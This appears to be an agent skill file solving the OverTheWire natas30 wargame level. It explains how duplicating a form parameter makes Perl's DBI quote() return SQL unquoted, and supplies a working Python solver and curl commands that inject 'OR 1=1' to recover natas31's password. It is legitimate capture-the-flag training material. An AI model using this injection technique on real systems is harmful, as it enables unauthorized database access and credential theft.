---
name: natas-30
description: Solve OverTheWire natas30 and recover natas31's password. natas30 is a Perl index.pl SQL login whose query is built with $dbh->quote(param('password')); because Perl's param() returns a list, submitting the password field twice feeds the 2nd value as quote()'s $data_type argument, and a numeric SQL type code makes DBI return the payload UNQUOTED, giving SQL injection. Input: natas30 username + password. Output: natas31's password, derived live.
---

# natas30 → natas31

## Weakness
`index.pl` (Perl, DBI/MySQL) builds the login query as:

```perl
my $query = "Select * FROM users where username =" . $dbh->quote(param('username'))
          . " and password ="                      . $dbh->quote(param('password'));
```

`DBI->quote($value, $data_type)` takes an optional second argument. In Perl,
`param('password')` evaluated in list context returns **every** value submitted
for that field. So if the `password` form field is sent **twice**, `quote` is
called as `quote($first, $second)` — the second value becomes `$data_type`.

When `$data_type` is a **numeric** SQL type code (e.g. `2`), DBI looks up a type
with empty literal prefix/suffix and returns the value **unquoted and unescaped**.
That turns the password position into a raw SQL injection point.

## Approach
Send the login POST with:
- `username=natas31`
- `password=0 OR 1=1 #`  (the injection payload; `#` comments out the rest)
- `password=2`           (numeric data_type → first password returned unquoted)

The query becomes:

```sql
Select * FROM users where username ='natas31' and password =0 OR 1=1 #...
```

`OR 1=1` matches, the row is returned, and the page prints
`here is your result:<br>natas31<password>`. The trailing 32 chars are
natas31's password.

Note: data_type `1` or `12` (string types) stay quoted and fail; any numeric
type code `2`–`8` works.

## Run (reachability)
The natas hosts are only reachable from the user's x1c machine
(machineId 2614def8-3f94-4cfb-9d61-3f6a88045151); the box is firewalled off.
Run the solver there. The embedded solver below derives the password live —
it is never hardcoded.

```python
#!/usr/bin/env python3
"""natas30 solver: recover natas31's password live."""
import sys, re, base64, urllib.request

def main():
    user, pw = sys.argv[1], sys.argv[2]
    url = "http://natas30.natas.labs.overthewire.org/index.pl"
    # password submitted twice: payload, then numeric data_type (2) to unquote it
    body = b"username=natas31&password=0+OR+1%3D1+%23&password=2"
    req = urllib.request.Request(url, data=body)
    tok = base64.b64encode(f"{user}:{pw}".encode()).decode()
    req.add_header("Authorization", "Basic " + tok)
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    html = urllib.request.urlopen(req, timeout=30).read().decode("latin-1")
    m = re.search(r"here is your result:<br>(\w+)", html)
    if not m:
        print("FAILED: no result row returned\n" + html, file=sys.stderr)
        sys.exit(1)
    print(m.group(1)[-32:])   # trailing 32 chars = natas31 password

if __name__ == "__main__":
    main()
```

Save as `solve.py` and run:

```
python solve.py natas30 <natas30_password>
```

Pure-curl equivalent (PowerShell on x1c):

```
curl.exe -s --user natas30:<pw> \
  --data-urlencode "username=natas31" \
  --data-urlencode "password=0 OR 1=1 #" \
  --data-urlencode "password=2" \
  http://natas30.natas.labs.overthewire.org/index.pl
```

## Verify
Authenticate to natas31 with the recovered password — expect HTTP 200:

```
curl.exe -s -o NUL -w "%{http_code}\n" --user natas31:<recovered> \
  http://natas31.natas.labs.overthewire.org/
```
